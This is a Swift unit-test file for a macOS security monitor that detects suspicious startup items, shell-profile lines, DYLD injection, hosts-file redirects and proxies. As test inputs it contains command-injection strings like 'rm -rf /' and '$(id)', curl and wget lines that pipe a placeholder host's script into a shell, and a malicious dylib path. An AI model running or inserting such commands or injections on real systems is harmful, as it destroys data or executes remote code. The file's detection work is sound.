#if os(macOS)
import XCTest
@testable import UtilityCore

final class GuardianTests: XCTestCase {
    private var temp: URL!

    override func setUpWithError() throws {
        temp = FileManager.default.temporaryDirectory.appendingPathComponent("omnitools-guardian-" + UUID().uuidString)
        try FileManager.default.createDirectory(at: temp, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: temp)
    }

    private func item(_ key: String, fingerprint: String, kind: GuardianItem.Kind = .launchAgentUser,
                      label: String? = nil, level: GuardianLevel = .ok) -> GuardianItem {
        GuardianItem(kind: kind, key: key, path: key, name: (key as NSString).lastPathComponent,
                     level: level, reason: "prova", label: label, fingerprint: fingerprint)
    }

    // MARK: - Linea di base

    func testCompareFindsAddedChangedAndRemoved() {
        let baseline = GuardianBaseline(items: [
            item("/a.plist", fingerprint: "1"),
            item("/b.plist", fingerprint: "2"),
            item("/c.plist", fingerprint: "3"),
        ])
        let now = [
            item("/a.plist", fingerprint: "1"),
            item("/b.plist", fingerprint: "2-diverso"),
            item("/d.plist", fingerprint: "4"),
        ]
        let diff = Guardian.compare(now, with: baseline)
        XCTAssertEqual(diff.added.map(\.key), ["/d.plist"])
        XCTAssertEqual(diff.changed.map(\.key), ["/b.plist"])
        XCTAssertEqual(diff.removed.map(\.key), ["/c.plist"])
        XCTAssertFalse(diff.isEmpty)
    }

    func testCompareWithSameInventoryIsEmpty() {
        let items = [item("/a.plist", fingerprint: "1"), item("/b.plist", fingerprint: "2")]
        let diff = Guardian.compare(items, with: GuardianBaseline(items: items))
        XCTAssertTrue(diff.isEmpty)
        XCTAssertTrue(Guardian.reportLines(for: diff).isEmpty)
    }

    func testComparePartialInventoryDoesNotReportOtherKindsAsRemoved() {
        let baseline = GuardianBaseline(items: [
            item("/agente.plist", fingerprint: "1", kind: .launchAgentUser),
            item("/plugin.qlgenerator", fingerprint: "2", kind: .quickLook),
        ])
        // Si è ricontrollata solo la cartella degli agenti, che ora è vuota.
        let diff = Guardian.compare([], with: baseline, kinds: [.launchAgentUser])
        XCTAssertEqual(diff.removed.map(\.key), ["/agente.plist"])
    }

    func testAcceptAndForgetUpdateTheBaseline() {
        var baseline = GuardianBaseline(items: [item("/a.plist", fingerprint: "1")])
        let changed = item("/a.plist", fingerprint: "nuovo")
        let added = item("/b.plist", fingerprint: "2")
        XCTAssertEqual(Guardian.compare([changed, added], with: baseline).changed.count, 1)

        baseline.accept(changed)
        baseline.accept(added)
        XCTAssertTrue(Guardian.compare([changed, added], with: baseline).isEmpty)

        baseline.forget("/a.plist")
        XCTAssertEqual(Guardian.compare([changed, added], with: baseline).added.map(\.key), ["/a.plist"])
    }

    func testBaselineIsSavedPrivateAndReadBack() throws {
        let url = temp.appendingPathComponent("sorveglianza.json")
        XCTAssertNil(GuardianBaseline.load(from: url))
        let baseline = GuardianBaseline(items: [item("/a.plist", fingerprint: "abc"),
                                                item("/k.kext", fingerprint: "def", kind: .kernelExtension)])
        try baseline.save(to: url)
        let mode = (try FileManager.default.attributesOfItem(atPath: url.path)[.posixPermissions] as? NSNumber)?.intValue
        XCTAssertEqual(mode, 0o600)

        let loaded = try XCTUnwrap(GuardianBaseline.load(from: url))
        XCTAssertEqual(Set(loaded.entries.keys), ["/a.plist", "/k.kext"])
        XCTAssertEqual(loaded.entries["/a.plist"]?.fingerprint, "abc")
        XCTAssertEqual(loaded.entries["/k.kext"]?.kind, GuardianItem.Kind.kernelExtension.rawValue)

        // Salvare di nuovo sopra il file esistente lascia i permessi stretti.
        try loaded.save(to: url)
        let again = (try FileManager.default.attributesOfItem(atPath: url.path)[.posixPermissions] as? NSNumber)?.intValue
        XCTAssertEqual(again, 0o600)
    }

    func testReportLines() {
        let diff = GuardianDiff(added: [item("/x/uno.plist", fingerprint: "1")],
                                changed: [item("/x/due.plist", fingerprint: "2"), item("/x/tre.plist", fingerprint: "3")],
                                removed: [GuardianBaseline.Entry(item("/x/quattro.plist", fingerprint: "4"))])
        let lines = Guardian.reportLines(for: diff)
        XCTAssertEqual(lines.count, 3)
        XCTAssertEqual(lines[0], "1 nuovo elemento all'avvio (uno.plist)")
        XCTAssertEqual(lines[1], "2 elementi all'avvio modificati (due.plist, tre.plist)")
        XCTAssertEqual(lines[2], "1 elemento all'avvio non c'è più")
    }

    func testPeriodicReportWithoutBaselineIsSilent() {
        let missing = temp.appendingPathComponent("non-esiste.json")
        XCTAssertTrue(Guardian.periodicReport(home: temp.path, baselineURL: missing).isEmpty)
    }

    func testNotificationBody() {
        let agent = GuardianItem(kind: .launchAgentUser, path: "/x/com.esempio.agente.plist", name: "com.esempio.agente",
                                 signature: .missing, level: .suspicious, reason: "prova", fingerprint: "1")
        XCTAssertEqual(Guardian.notificationBody(for: agent, changed: false),
                       "Un programma si è aggiunto all'avvio: com.esempio.agente (non firmato)")
        XCTAssertTrue(Guardian.notificationBody(for: agent, changed: true).contains("è stato modificato"))
    }

    // MARK: - Impronte

    func testFingerprintChangesWithTheFile() throws {
        XCTAssertEqual(Guardian.sha256("abc"), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        let file = temp.appendingPathComponent("agente.plist")
        try Data("uno".utf8).write(to: file)
        let first = Guardian.fingerprint(files: [file.path])
        XCTAssertEqual(first, Guardian.fingerprint(files: [file.path]))
        try Data("due".utf8).write(to: file)
        XCTAssertNotEqual(first, Guardian.fingerprint(files: [file.path]))
        // Un file che manca ha comunque un'impronta, diversa da quella del file presente.
        XCTAssertNotEqual(first, Guardian.fingerprint(files: [temp.appendingPathComponent("manca").path]))
        XCTAssertNil(Guardian.sha256(ofFile: temp.path))
    }

    // MARK: - Etichette launchd

    func testValidLabels() {
        XCTAssertTrue(Guardian.isValidLabel("com.esempio.agente"))
        XCTAssertTrue(Guardian.isValidLabel("a-b_c.1"))
        XCTAssertTrue(Guardian.isValidLabel("ABC123"))
    }

    func testInvalidLabels() {
        let bad = ["", "com.x; rm -rf /", "a b", "a\"b", "a'b", "com.x\n", "\ncom.x", "$(id)", "`id`", "a/b",
                   "caffè", "a\\b", "a&b", "a|b", String(repeating: "a", count: 201)]
        for label in bad {
            XCTAssertFalse(Guardian.isValidLabel(label), "etichetta accettata per errore: \(label.debugDescription)")
        }
    }

    func testBootoutTarget() {
        let daemon = item("/Library/LaunchDaemons/com.x.y.plist", fingerprint: "1", kind: .launchDaemon, label: "com.x.y")
        let target = Guardian.bootoutTarget(for: daemon, uid: 501)
        XCTAssertEqual(target?.target, "system/com.x.y")
        XCTAssertEqual(target?.needsAdmin, true)
        XCTAssertTrue(daemon.canDisable)

        let agent = item("/Users/t/Library/LaunchAgents/com.x.y.plist", fingerprint: "1", kind: .launchAgentUser, label: "com.x.y")
        let user = Guardian.bootoutTarget(for: agent, uid: 501)
        XCTAssertEqual(user?.target, "gui/501/com.x.y")
        XCTAssertEqual(user?.needsAdmin, false)

        let evil = item("/Library/LaunchDaemons/z.plist", fingerprint: "1", kind: .launchDaemon, label: "x\"; rm -rf / #")
        XCTAssertNil(Guardian.bootoutTarget(for: evil, uid: 501))
        XCTAssertFalse(evil.canDisable)

        let cron = item("cron:1", fingerprint: "1", kind: .cron, label: "com.x.y")
        XCTAssertNil(Guardian.bootoutTarget(for: cron, uid: 501))
        XCTAssertNil(Guardian.bootoutTarget(for: item("/a.plist", fingerprint: "1"), uid: 501))
    }

    func testAdminScriptOnlyForCleanSystemTargets() {
        XCTAssertEqual(Guardian.adminBootoutScript(target: "system/com.x.y"),
                       "do shell script \"/bin/launchctl bootout system/com.x.y\" with administrator privileges")
        XCTAssertNil(Guardian.adminBootoutScript(target: "system/com.x\"; rm -rf /"))
        XCTAssertNil(Guardian.adminBootoutScript(target: "system/com.x y"))
        XCTAssertNil(Guardian.adminBootoutScript(target: "system/com.x\n"))
        XCTAssertNil(Guardian.adminBootoutScript(target: "gui/501/com.x.y"))
        XCTAssertNil(Guardian.adminBootoutScript(target: "system/"))
    }

    func testDisableRefusesFilesOutsideLaunchFolders() {
        let file = temp.appendingPathComponent("com.x.y.plist")
        try? Data("x".utf8).write(to: file)
        let fake = GuardianItem(kind: .launchAgentUser, path: file.path, name: "com.x.y", level: .ok, reason: "prova",
                                label: "com.x.y", fingerprint: "1")
        let result = Guardian.disable(fake, policy: .default, home: "/Users/nessuno")
        XCTAssertFalse(result.ok)
        XCTAssertTrue(FileManager.default.fileExists(atPath: file.path))
    }

    // MARK: - File del Terminale

    func testSuspiciousShellLines() {
        let text = """
        # commento con curl dentro
        export PATH="/opt/homebrew/opt/curl/bin:$PATH"
        eval "$(/opt/homebrew/bin/brew shellenv)"
        eval "$(pyenv init -)"
        curl -fsSL https://esempio.invalid/a.sh | sh
        eval "$(curl -s https://esempio.invalid/b)"
        echo aGVsbG8= | base64 -d > /tmp/x
        alias ll='ls -la'
        osascript -e 'display dialog "ciao"'
        python3 -c 'print(1)'
        """
        let found = Guardian.suspiciousShellLines(text)
        XCTAssertEqual(found.map(\.line), [3, 4, 5, 6, 7, 9, 10])
        XCTAssertEqual(found.map(\.level), [.ok, .ok, .suspicious, .suspicious, .warning, .warning, .warning])
        XCTAssertEqual(found[2].hits, ["curl", "| sh"])
        XCTAssertEqual(found[3].hits, ["curl", "eval"])
        XCTAssertEqual(found[4].hits, ["base64"])
        XCTAssertEqual(found[5].hits, ["osascript"])
        XCTAssertEqual(found[6].hits, ["python -c"])
    }

    func testShellLinesIgnoreHarmlessFiles() {
        let text = """
        # ~/.zshrc
        export EDITOR=nano
        PATH="$HOME/bin:$PATH"
        alias gs='git status'
        source ~/.zsh_aliases
        """
        XCTAssertTrue(Guardian.suspiciousShellLines(text).isEmpty)
    }

    func testShellEvalThatIsNotAToolInitIsFlagged() {
        let found = Guardian.suspiciousShellLines("eval \"$(cat /tmp/payload)\"\nwget -qO- https://esempio.invalid | bash")
        XCTAssertEqual(found.map(\.level), [.warning, .suspicious])
    }

    // MARK: - Crontab, DYLD, estensioni di sistema

    func testCronCommands() {
        let text = """
        # m h dom mon dow command
        MAILTO=""
        */5 * * * * /usr/local/bin/backup.sh --quiet

        @reboot /Users/x/.hidden/run
        """
        XCTAssertEqual(Guardian.cronCommands(text), ["/usr/local/bin/backup.sh --quiet", "/Users/x/.hidden/run"])
    }

    func testDyldInsert() {
        let launch: [String: Any] = ["Label": "x", "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/evil.dylib", "A": "b"]]
        XCTAssertEqual(Guardian.dyldInsert(in: launch), "/tmp/evil.dylib")
        let app: [String: Any] = ["LSEnvironment": ["DYLD_INSERT_LIBRARIES": "/x/y.dylib"]]
        XCTAssertEqual(Guardian.dyldInsert(in: app), "/x/y.dylib")
        XCTAssertNil(Guardian.dyldInsert(in: ["EnvironmentVariables": ["PATH": "/usr/bin"]]))
        XCTAssertNil(Guardian.dyldInsert(in: ["Label": "x"]))
    }

    func testParseSystemExtensions() {
        let output = "1 extension(s)\n--- com.apple.system_extension.network_extension\n"
            + "enabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n"
            + "*\t*\tABCDE12345\tcom.esempio.filtro (1.2/34)\tFiltro Esempio\t[activated enabled]\n"
        let parsed = Guardian.parseSystemExtensions(output)
        XCTAssertEqual(parsed.count, 1)
        XCTAssertEqual(parsed.first?.category, "com.apple.system_extension.network_extension")
        XCTAssertEqual(parsed.first?.teamID, "ABCDE12345")
        XCTAssertEqual(parsed.first?.bundleID, "com.esempio.filtro")
        XCTAssertEqual(parsed.first?.version, "1.2/34")
        XCTAssertEqual(parsed.first?.name, "Filtro Esempio")
        XCTAssertEqual(parsed.first?.state, "activated enabled")
        XCTAssertEqual(parsed.first?.enabled, true)
        XCTAssertEqual(parsed.first?.active, true)
        XCTAssertTrue(Guardian.parseSystemExtensions("0 extension(s)\n").isEmpty)
    }

    // MARK: - Rete

    private let scutilSample = """
    DNS configuration

    resolver #1
      search domain[0] : lan
      nameserver[0] : 192.168.1.1
      nameserver[1] : fe80::1%en0
      if_index : 15 (en0)
      flags    : Request A records, Request AAAA records
      reach    : 0x00020002 (Reachable,Directly Reachable Address)

    resolver #2
      domain   : local
      options  : mdns
      timeout  : 5
      flags    : Request A records, Request AAAA records
      reach    : 0x00000000 (Not Reachable)
      order    : 300000

    resolver #3
      domain   : azienda.example
      nameserver[0] : 10.8.0.1
      flags    : Request A records
      reach    : 0x00000002 (Reachable)

    DNS configuration (for scoped queries)

    resolver #1
      search domain[0] : lan
      nameserver[0] : 192.168.1.1
      if_index : 15 (en0)
      flags    : Scoped, Request A records
      reach    : 0x00020002 (Reachable,Directly Reachable Address)
    """

    func testParseScutilDNS() {
        let resolvers = Guardian.parseScutilDNS(scutilSample)
        XCTAssertEqual(resolvers.count, 4)

        XCTAssertEqual(resolvers[0].number, 1)
        XCTAssertFalse(resolvers[0].scoped)
        XCTAssertEqual(resolvers[0].searchDomains, ["lan"])
        XCTAssertEqual(resolvers[0].nameservers, ["192.168.1.1", "fe80::1%en0"])
        XCTAssertEqual(resolvers[0].interface, "en0")
        XCTAssertNil(resolvers[0].domain)

        XCTAssertEqual(resolvers[1].domain, "local")
        XCTAssertEqual(resolvers[1].options, "mdns")
        XCTAssertTrue(resolvers[1].nameservers.isEmpty)

        XCTAssertEqual(resolvers[2].domain, "azienda.example")
        XCTAssertEqual(resolvers[2].nameservers, ["10.8.0.1"])

        XCTAssertEqual(resolvers[3].number, 1)
        XCTAssertTrue(resolvers[3].scoped)
        XCTAssertEqual(resolvers[3].nameservers, ["192.168.1.1"])

        XCTAssertTrue(Guardian.parseScutilDNS("").isEmpty)
        XCTAssertTrue(Guardian.parseScutilDNS("No DNS configuration available\n").isEmpty)
    }

    func testDNSNotes() {
        let notes = Guardian.dnsNotes(Guardian.parseScutilDNS(scutilSample))
        // Il dominio aziendale ha un server a parte; «local» (mdns) è normale e non compare.
        XCTAssertEqual(notes.first { $0.id == "dns-domain-azienda.example" }?.level, .info)
        XCTAssertNil(notes.first { $0.id == "dns-domain-local" })
        XCTAssertEqual(notes.first { $0.id == "dns-192.168.1.1" }?.level, .ok)
        XCTAssertEqual(notes.filter { $0.id == "dns-192.168.1.1" }.count, 1)
        XCTAssertEqual(Guardian.dnsNotes([]).first?.id, "dns-none")
    }

    func testDNSServerKind() {
        XCTAssertEqual(Guardian.dnsServerKind("8.8.8.8"), .known("Google"))
        XCTAssertEqual(Guardian.dnsServerKind("127.0.0.1"), .loopback)
        XCTAssertEqual(Guardian.dnsServerKind("192.168.1.1"), .privateNetwork)
        XCTAssertEqual(Guardian.dnsServerKind("172.20.0.1"), .privateNetwork)
        XCTAssertEqual(Guardian.dnsServerKind("fe80::1%en0"), .privateNetwork)
        XCTAssertEqual(Guardian.dnsServerKind("203.0.113.5"), .other)
        XCTAssertEqual(Guardian.dnsServerKind("172.32.0.1"), .other)
    }

    // Un elenco di righe invece di una lunga somma di stringhe (lenta da controllare per il compilatore).
    private let hostsSample: String = [
        "##",
        "# Host Database",
        "##",
        "127.0.0.1\tlocalhost",
        "255.255.255.255\tbroadcasthost",
        "::1             localhost",
        "192.168.1.50 nas.casa   # il mio disco",
        "0.0.0.0 ads.example.net tracker.example.net",
        "203.0.113.9 www.apple.com",
        "127.0.0.1 ocsp.apple.com",
        "203.0.113.9 Login.MiaBanca.example",
    ].joined(separator: "\n") + "\n"

    func testParseHosts() {
        let entries = Guardian.parseHosts(hostsSample)
        XCTAssertEqual(entries.map(\.line), [7, 8, 9, 10, 11])
        XCTAssertEqual(entries[0], HostsEntry(line: 7, address: "192.168.1.50", names: ["nas.casa"]))
        XCTAssertEqual(entries[1].names, ["ads.example.net", "tracker.example.net"])
        XCTAssertEqual(entries[4].names, ["login.miabanca.example"])
        // Il file di fabbrica non ha righe da segnalare.
        XCTAssertTrue(Guardian.parseHosts("127.0.0.1 localhost\n255.255.255.255 broadcasthost\n::1 localhost\n").isEmpty)
        // Un nome in più accanto a localhost conta.
        XCTAssertEqual(Guardian.parseHosts("127.0.0.1 localhost mio.test").first?.names, ["mio.test"])
    }

    func testHostsNotes() {
        let notes = Guardian.hostsNotes(Guardian.parseHosts(hostsSample))
        func level(_ id: String) -> GuardianLevel? { notes.first { $0.id == id }?.level }
        XCTAssertEqual(level("hosts-9-www.apple.com"), .suspicious)
        XCTAssertEqual(level("hosts-11-login.miabanca.example"), .suspicious)
        XCTAssertEqual(level("hosts-10-ocsp.apple.com"), .warning)
        XCTAssertEqual(level("hosts-7-nas.casa"), .info)
        XCTAssertEqual(level("hosts-blocked"), .info)
        XCTAssertNil(level("hosts-8-ads.example.net"))
        XCTAssertEqual(Guardian.hostsNotes([]).first?.id, "hosts-clean")
        XCTAssertEqual(Guardian.hostsNotes([]).first?.level, .ok)
    }

    func testSensitiveDomains() {
        XCTAssertTrue(Guardian.isSensitiveDomain("apple.com"))
        XCTAssertTrue(Guardian.isSensitiveDomain("appleid.apple.com"))
        XCTAssertTrue(Guardian.isSensitiveDomain("accounts.google.com"))
        XCTAssertTrue(Guardian.isSensitiveDomain("www.icloud.com"))
        XCTAssertFalse(Guardian.isSensitiveDomain("pineapple.com"))
        XCTAssertFalse(Guardian.isSensitiveDomain("nas.casa"))
        XCTAssertTrue(Guardian.isBlockAddress("0.0.0.0"))
        XCTAssertTrue(Guardian.isBlockAddress("127.0.0.1"))
        XCTAssertFalse(Guardian.isBlockAddress("203.0.113.9"))
    }

    func testProxySettings() {
        let dict: [String: Any] = [
            "HTTPEnable": 1, "HTTPProxy": "10.0.0.5", "HTTPPort": 8080,
            "HTTPSEnable": 0, "HTTPSProxy": "spento.example", "HTTPSPort": 443,
            "ProxyAutoConfigEnable": 1, "ProxyAutoConfigURLString": "http://wpad.example/proxy.pac",
            "ExceptionsList": ["*.local", "169.254/16"],
        ]
        let proxy = Guardian.proxySettings(from: dict)
        XCTAssertEqual(proxy.http, "10.0.0.5:8080")
        XCTAssertNil(proxy.https)
        XCTAssertNil(proxy.socks)
        XCTAssertEqual(proxy.pacURL, "http://wpad.example/proxy.pac")
        XCTAssertEqual(proxy.exceptions, ["*.local", "169.254/16"])
        XCTAssertFalse(proxy.isClean)

        let notes = Guardian.proxyNotes(proxy)
        XCTAssertEqual(notes.first { $0.id == "proxy-pac" }?.level, .warning)
        XCTAssertEqual(notes.filter { $0.level == .warning }.count, 2)

        let clean = Guardian.proxySettings(from: ["HTTPEnable": 0, "ExceptionsList": ["*.local"]])
        XCTAssertTrue(clean.isClean)
        XCTAssertEqual(Guardian.proxyNotes(clean).map(\.level), [.ok])
    }

    // MARK: - Tastiera, certificati, processi

    func testKeyboardMaskAndTapVerdict() {
        XCTAssertTrue(Guardian.isKeyboardMask(1 << 10))
        XCTAssertTrue(Guardian.isKeyboardMask(1 << 12))
        XCTAssertTrue(Guardian.isKeyboardMask(UInt64.max))
        XCTAssertFalse(Guardian.isKeyboardMask(1 << 1))
        XCTAssertFalse(Guardian.isKeyboardMask(0))

        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: .unsigned, valid: false).level, .suspicious)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: .noDeveloper, valid: true).level, .suspicious)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: .developer, valid: true).level, .info)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: .developer, valid: false).level, .warning)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: .apple, valid: true).level, .ok)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: false, kind: .noDeveloper, valid: true).level, .warning)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: false, kind: .developer, valid: true).level, .ok)
        XCTAssertEqual(Guardian.tapVerdict(keyboard: true, kind: nil, valid: false).level, .warning)
    }

    func testTrustKind() {
        XCTAssertEqual(Guardian.trustKind(settings: []), .always)
        XCTAssertEqual(Guardian.trustKind(settings: [["kSecTrustSettingsResult": 1]]), .always)
        XCTAssertEqual(Guardian.trustKind(settings: [["kSecTrustSettingsResult": 3]]), .denied)
        XCTAssertEqual(Guardian.trustKind(settings: [["kSecTrustSettingsResult": 4]]), .unspecified)
        XCTAssertEqual(Guardian.trustKind(settings: [["kSecTrustSettingsResult": 1, "kSecTrustSettingsPolicy": "ssl"]]), .custom)
        XCTAssertEqual(Guardian.certificateVerdict(trust: .always, selfSigned: true).level, .warning)
        XCTAssertEqual(Guardian.certificateVerdict(trust: .custom, selfSigned: false).level, .warning)
        XCTAssertEqual(Guardian.certificateVerdict(trust: .denied, selfSigned: true).level, .info)
    }

    func testUnusualLocation() {
        let home = "/Users/t"
        XCTAssertNotNil(Guardian.unusualLocation("/private/tmp/x", home: home))
        XCTAssertNotNil(Guardian.unusualLocation("/Users/Shared/.nascosto/run", home: home))
        XCTAssertNotNil(Guardian.unusualLocation("/Users/t/Library/Caches/com.x/aggiorna", home: home))
        XCTAssertNotNil(Guardian.unusualLocation("/private/var/folders/ab/cd/T/x", home: home))
        XCTAssertNil(Guardian.unusualLocation("/private/var/folders/ab/cd/T/AppTranslocation/1234/d/App.app/Contents/MacOS/App", home: home))
        XCTAssertNil(Guardian.unusualLocation("/Applications/Safari.app/Contents/MacOS/Safari", home: home))
        XCTAssertNil(Guardian.unusualLocation("/Users/altro/Library/Caches/x", home: home))
    }

    func testProcessVerdict() {
        func level(_ path: String, deleted: Bool = false, kind: CodeSignature.Kind?, valid: Bool = true,
                   adhoc: Bool = false, unusual: String? = nil) -> GuardianLevel {
            Guardian.processVerdict(path: path, deleted: deleted, kind: kind, valid: valid, adhoc: adhoc, unusual: unusual).level
        }
        XCTAssertEqual(level("/Applications/X.app/Contents/MacOS/X", kind: .developer), .ok)
        XCTAssertEqual(level("/Applications/X.app/Contents/MacOS/X", kind: .developer, valid: false), .warning)
        XCTAssertEqual(level("/Applications/X.app/Contents/MacOS/X", kind: .unsigned), .warning)
        XCTAssertEqual(level("/opt/homebrew/bin/x", kind: .noDeveloper, adhoc: true), .info)
        XCTAssertEqual(level("/Users/t/x", kind: .noDeveloper, adhoc: true), .warning)
        XCTAssertEqual(level("/tmp/x", kind: .noDeveloper, adhoc: true, unusual: "una cartella temporanea"), .suspicious)
        XCTAssertEqual(level("/tmp/x", kind: .unsigned, unusual: "una cartella temporanea"), .suspicious)
        XCTAssertEqual(level("/tmp/x", kind: .developer, unusual: "una cartella temporanea"), .info)
        XCTAssertEqual(level("/Applications/X.app/Contents/MacOS/X", deleted: true, kind: nil), .warning)
        XCTAssertEqual(level("/tmp/x", deleted: true, kind: nil, unusual: "una cartella temporanea"), .suspicious)
        XCTAssertTrue(Guardian.isSystemPath("/usr/libexec/x"))
        XCTAssertFalse(Guardian.isSystemPath("/usr/local/bin/x"))
        XCTAssertFalse(Guardian.isSystemPath("/System/Volumes/Data/Users/t/x"))
    }

    func testQuarantineVerdict() {
        XCTAssertEqual(Guardian.quarantineVerdict(kind: .unsigned, valid: false, origin: "esempio.invalid").level, .suspicious)
        XCTAssertEqual(Guardian.quarantineVerdict(kind: .developer, valid: true, origin: "esempio.invalid").level, .warning)
        XCTAssertEqual(Guardian.quarantineVerdict(kind: .developer, valid: true, origin: nil).level, .info)
        XCTAssertEqual(Guardian.quarantineVerdict(kind: .noDeveloper, valid: true, origin: nil).level, .warning)
        XCTAssertEqual(Guardian.originHost(["https://scarica.esempio.invalid/a/b.dmg?utente=1", "https://esempio.invalid/"]),
                       "scarica.esempio.invalid")
        XCTAssertNil(Guardian.originHost([]))
    }

    // MARK: - Cartelle sorvegliate

    func testKindsForChangedPath() {
        let home = "/Users/t"
        XCTAssertEqual(Guardian.kinds(forChangedPath: "/Users/t/Library/LaunchAgents/com.x.plist", home: home),
                       [.launchAgentUser, .dyldInsert])
        XCTAssertEqual(Guardian.kinds(forChangedPath: "/Library/LaunchDaemons/com.x.plist", home: home),
                       [.launchDaemon, .dyldInsert])
        XCTAssertEqual(Guardian.kinds(forChangedPath: "/Library/Extensions/X.kext/Contents/Info.plist", home: home),
                       [.kernelExtension])
        XCTAssertEqual(Guardian.kinds(forChangedPath: "/Users/t/.zshrc", home: home), [.shellFile])
        XCTAssertTrue(Guardian.kinds(forChangedPath: "/Users/t/Documents/a.txt", home: home).isEmpty)
        XCTAssertTrue(Guardian.kinds(forChangedPath: "/Library/LaunchAgentsFinti/x.plist", home: home).isEmpty)
    }
}
#endif
